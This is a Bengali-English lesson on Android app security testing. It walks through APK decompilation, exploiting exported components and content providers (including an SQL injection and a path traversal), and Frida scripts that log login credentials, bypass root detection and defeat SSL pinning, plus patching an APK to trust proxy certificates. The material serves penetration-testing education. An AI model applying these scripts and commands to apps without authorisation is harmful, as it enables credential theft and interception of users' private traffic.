# ক্লাস ০৬: Android App Hacking — APK Analysis, Frida, SSL Pinning Bypass 📱

> **লেভেল:** Advanced | **সময়:** ৬ ঘণ্টা | **পূর্বশর্ত:** Java basics, Burp Suite (v5 ক্লাস ০৩)

---

## 🎯 এই ক্লাসে যা শিখব

- Android architecture ও attack surface
- APK decompile ও source code analysis
- Frida dynamic instrumentation
- SSL pinning bypass
- Deep link abuse
- Intent injection
- Exported component exploitation
- Android backup abuse
- Root detection bypass
- Real bug bounty findings

---

## 🏗️ Android Attack Surface

```
Android App Components:
┌──────────────────────────────────────────────┐
│ Activity      → Screen/UI                     │  ← Exported? Direct open!
│ Service       → Background task               │  ← Exported? Trigger it!
│ BroadcastReceiver → System event responder    │  ← Exported? Inject events!
│ ContentProvider → Data store                  │  ← Exported? Read data!
│ APK Storage   → /data/data/pkg/files, SharedPrefs │  ← Unencrypted data?
│ Network       → HTTP/HTTPS traffic            │  ← SSL pinning bypass!
│ Intents       → Inter-process messages        │  ← Intent injection!
└──────────────────────────────────────────────┘

Attack Tools:
• jadx / apktool    → decompile APK
• Frida / objection → dynamic instrumentation
• ADB               → Android Debug Bridge
• Burp Suite        → network traffic
• MobSF             → automated analysis
```

---

## 🔧 Environment Setup

```bash
# ══════════════════════════════════════
# SETUP TOOLS
# ══════════════════════════════════════
# jadx (decompile APK to Java):
sudo apt install jadx
# Or download: https://github.com/skylot/jadx

# apktool (decompile to smali):
sudo apt install apktool

# ADB (Android Debug Bridge):
sudo apt install adb

# Frida (dynamic instrumentation):
pip3 install frida-tools
pip3 install frida
# frida-server must run on device!

# Objection (Frida-powered runtime exploration):
pip3 install objection

# MobSF (automated static analysis):
git clone https://github.com/MobSF/Mobile-Security-Framework-MobSF
cd Mobile-Security-Framework-MobSF
./setup.sh
./run.sh  # Web UI at http://localhost:8000

# ══════════════════════════════════════
# ANDROID EMULATOR / DEVICE SETUP
# ══════════════════════════════════════
# Option 1: Android Studio emulator (x86, rootable):
# Create AVD with "Google APIs" image → root easily!

# Get root shell:
adb shell
su  # if rooted

# Option 2: Physical rooted device
# Option 3: Genymotion (easy root)

# ADB basic commands:
adb devices                                  # list connected
adb install app.apk                          # install APK
adb uninstall com.example.app               # remove
adb shell                                    # get shell
adb logcat | grep "com.example"             # app logs
adb pull /data/data/com.example.app/ ./     # extract app data (root)
adb backup -f backup.ab -apk com.example   # backup app
```

---

## 📦 APK Analysis

```bash
# ══════════════════════════════════════
# EXTRACT & DECOMPILE APK
# ══════════════════════════════════════
# APK = ZIP file → unzip it:
cp app.apk app.zip && unzip app.zip -d app_contents

# APK structure:
# AndroidManifest.xml  → app permissions, components
# classes.dex          → compiled Java code
# res/                 → resources, layouts, strings
# assets/              → raw assets (certs, configs)
# lib/                 → native libraries (.so files)

# Decompile with jadx:
jadx -d output/ app.apk      # decompile to Java
jadx-gui app.apk              # GUI version

# Decompile with apktool (smali + manifest):
apktool d app.apk -o app_decoded

# ══════════════════════════════════════
# STATIC ANALYSIS
# ══════════════════════════════════════
# 1. Read AndroidManifest.xml:
cat app_decoded/AndroidManifest.xml

# Key things to look for:
# android:exported="true" → accessible from outside!
# android:allowBackup="true" → data extractable
# android:debuggable="true" → debug hooks available
# Permissions: INTERNET, READ_CONTACTS, CAMERA, etc.

# 2. Find hardcoded secrets in source:
grep -r "password\|secret\|api_key\|token\|privatekey" output/ --include="*.java" -l
grep -r "http://\|https://" output/ --include="*.java" -l
grep -r "AWS\|Bearer\|sk-\|pk_" output/ --include="*.java"

# 3. Find interesting endpoints:
grep -rE "https?://[a-zA-Z0-9./_-]+" output/ --include="*.java" \
    | grep -v "android\|google\|schema\|example"

# 4. Check SharedPreferences (stores key-value data):
# After installing, pull from device:
adb pull /data/data/com.example.app/shared_prefs /tmp/prefs
cat /tmp/prefs/*.xml  # often has tokens, session data!

# 5. Check strings.xml for API keys:
cat app_decoded/res/values/strings.xml | grep -i "key\|token\|secret\|url"

# ══════════════════════════════════════
# EXPORTED COMPONENT EXPLOITATION
# ══════════════════════════════════════
# Check all exported components:
grep -i "exported=\"true\"" app_decoded/AndroidManifest.xml

# Trigger exported Activity directly:
adb shell am start -n "com.example.app/.admin.AdminActivity"
# → Opens admin panel without authentication!

# Trigger exported Service:
adb shell am startservice -n "com.example.app/.DataSyncService" \
    --es action "sync_all"

# Send broadcast to exported Receiver:
adb shell am broadcast -a "com.example.app.ADMIN_ACTION" \
    --es command "reset_admin_password"

# Deep link abuse:
# If app handles: myapp://profile?userId=123
adb shell am start -W \
    -a android.intent.action.VIEW \
    -d "myapp://admin/dashboard" \
    com.example.app
# → Might bypass auth if deep link not properly validated!

# ══════════════════════════════════════
# CONTENT PROVIDER EXPLOITATION
# ══════════════════════════════════════
# List content providers:
adb shell content query --uri "content://com.example.app.provider/users"

# SQL injection via content provider:
adb shell content query \
    --uri "content://com.example.app.provider/notes" \
    --where "id=1 OR 1=1--"

# File provider path traversal:
curl "content://com.example.fileprovider/root/../../etc/passwd" \
    # (via Intent in 3rd party app)
```

---

## 🔬 Frida & Dynamic Instrumentation

```bash
# ══════════════════════════════════════
# FRIDA SETUP
# ══════════════════════════════════════
# Download frida-server for device architecture:
# https://github.com/frida/frida/releases
# arm64: frida-server-16.x.x-android-arm64.xz
# x86_64: frida-server-16.x.x-android-x86_64.xz

# Push to device and run:
adb push frida-server /data/local/tmp/
adb shell chmod 755 /data/local/tmp/frida-server
adb shell /data/local/tmp/frida-server &

# Test connection:
frida-ps -U             # list processes on USB device
frida-ps -U -a          # list all + package names

# ══════════════════════════════════════
# FRIDA SCRIPTING
# ══════════════════════════════════════
# Hook a method to intercept calls:
cat > hook_login.js << 'JS'
Java.perform(function() {
    // Hook the login function
    var LoginActivity = Java.use("com.example.app.LoginActivity");

    LoginActivity.checkPassword.implementation = function(username, password) {
        console.log("[*] Login attempt: " + username + " / " + password);
        // Let it proceed but log the credentials:
        var result = this.checkPassword(username, password);
        console.log("[*] Login result: " + result);
        return result;  // return original result
        // Or return true to bypass auth:
        // return true;
    };
});
JS

frida -U -f com.example.app -l hook_login.js --no-pause

# Bypass root detection:
cat > bypass_root.js << 'JS'
Java.perform(function() {
    // Method 1: Hook RootBeer library
    try {
        var RootBeer = Java.use("com.scottyab.rootbeer.RootBeer");
        RootBeer.isRooted.implementation = function() {
            console.log("[*] isRooted() → returning false");
            return false;
        };
    } catch(e) {}

    // Method 2: Hook file existence checks
    var File = Java.use("java.io.File");
    File.exists.implementation = function() {
        var name = this.getAbsolutePath();
        if (name.indexOf("su") !== -1 || name.indexOf("magisk") !== -1) {
            console.log("[*] Hiding: " + name);
            return false;
        }
        return this.exists();
    };
});
JS

frida -U -f com.example.app -l bypass_root.js --no-pause

# Dump all method calls (tracing):
frida-trace -U -f com.example.app -j "*!*login*"
frida-trace -U -f com.example.app -j "*!*crypto*" -j "*!*encrypt*"
```

---

## 🔒 SSL Pinning Bypass

```bash
# ══════════════════════════════════════
# WHAT IS SSL PINNING?
# ══════════════════════════════════════
# App hardcodes server's certificate/key
# Rejects Burp's proxy certificate!
# Must bypass to intercept traffic

# ══════════════════════════════════════
# METHOD 1: OBJECTION (easiest!)
# ══════════════════════════════════════
# Launch app with objection:
objection -g com.example.app explore

# Inside objection:
android sslpinning disable  # ← magic command!
# Now Burp can intercept all HTTPS!

# Other useful objection commands:
android hooking list classes
android hooking list class_methods com.example.app.CryptoHelper
android hooking watch method com.example.app.LoginActivity.checkPassword
android keystore list  # extract stored keys!

# ══════════════════════════════════════
# METHOD 2: FRIDA SCRIPT
# ══════════════════════════════════════
cat > ssl_bypass.js << 'JS'
// Universal SSL pinning bypass
// Works on OkHttp, Retrofit, custom TrustManager

Java.perform(function() {
    // Bypass OkHttp CertificatePinner:
    try {
        var OkHttpClient = Java.use("okhttp3.OkHttpClient");
        OkHttpClient.certificatePinner.implementation = function() {
            return null;
        };
    } catch(e) {}

    // Create permissive TrustManager:
    var TrustManager = Java.registerClass({
        implements: [Java.use("javax.net.ssl.X509TrustManager")],
        name: "com.attack.TrustManager",
        methods: {
            checkClientTrusted: function(chain, authType) {},
            checkServerTrusted: function(chain, authType) {},
            getAcceptedIssuers: function() { return []; }
        }
    });

    var SSLContext = Java.use("javax.net.ssl.SSLContext");
    SSLContext.init.overload(
        "[Ljavax.net.ssl.KeyManager;",
        "[Ljavax.net.ssl.TrustManager;",
        "java.security.SecureRandom"
    ).implementation = function(km, tm, sr) {
        console.log("[*] SSLContext.init() hooked → injecting permissive TrustManager");
        this.init(km, [TrustManager.$new()], sr);
    };

    console.log("[*] SSL pinning bypass loaded!");
});
JS

frida -U -f com.example.app -l ssl_bypass.js --no-pause

# ══════════════════════════════════════
# METHOD 3: APKTOOL PATCH (no root needed!)
# ══════════════════════════════════════
# Decompile → patch network_security_config.xml → recompile → sign

# Step 1: Decompile:
apktool d app.apk -o app_patched

# Step 2: Create/edit network security config:
cat > app_patched/res/xml/network_security_config.xml << 'XML'
<?xml version="1.0" encoding="utf-8"?>
<network-security-config>
    <base-config cleartextTrafficPermitted="true">
        <trust-anchors>
            <certificates src="system"/>
            <certificates src="user"/>  <!-- Trust user certs (Burp!) -->
        </trust-anchors>
    </base-config>
</network-security-config>
XML

# Step 3: Recompile:
apktool b app_patched -o app_patched.apk

# Step 4: Sign APK:
keytool -genkey -v -keystore keystore.jks -alias key \
    -keyalg RSA -keysize 2048 -validity 10000 -storepass password \
    -keypass password -dname "CN=Hacker, O=Evil, C=US"

jarsigner -verbose -sigalg SHA1withRSA -digestalg SHA1 \
    -keystore keystore.jks app_patched.apk key -storepass password

# Step 5: Install:
adb install app_patched.apk
```

---

## 🎩 Pro Tips

```bash
# Tip 1: MobSF for quick automated scan
# Upload APK at http://localhost:8000
# Gets: hardcoded secrets, exported components, dangerous API calls
# Takes 2 minutes → great starting point!

# Tip 2: logcat reveals EVERYTHING
adb logcat | grep -i "com.example\|TAG:MyApp\|password\|token\|error"
# Apps often log sensitive data in debug builds!

# Tip 3: ADB backup (no root needed):
adb backup -f backup.ab -apk com.example.app
java -jar abe.jar unpack backup.ab backup.tar
tar -xf backup.tar
# → App's SharedPreferences, databases, files!

# Tip 4: objection for all-in-one runtime analysis
# It wraps Frida with easy commands:
# android root disable  # disable root checks
# android sslpinning disable  # bypass SSL pinning
# android clipboard monitor  # watch clipboard
# memory search --string "password"  # search memory!

# Tip 5: Check for Firebase misconfiguration
# Firebase database URL in strings.xml or network calls
# Test: https://YOUR_PROJECT.firebaseio.com/.json
# If returns data → PUBLIC database!
curl "https://project-default-rtdb.firebaseio.com/.json"
```

---

## ✅ চেকলিস্ট

- [ ] jadx দিয়ে APK decompile করে source code পড়েছি
- [ ] AndroidManifest.xml-এ exported components খুঁজেছি
- [ ] ADB দিয়ে exported Activity directly launch করেছি
- [ ] Frida সেটআপ করে method hook করেছি
- [ ] objection দিয়ে SSL pinning bypass করেছি
- [ ] Burp দিয়ে Android app-এর HTTPS traffic intercept করেছি
- [ ] SharedPreferences থেকে sensitive data extract করেছি
- [ ] MobSF দিয়ে APK automated scan করেছি
- [ ] Root detection bypass করেছি (Frida script)
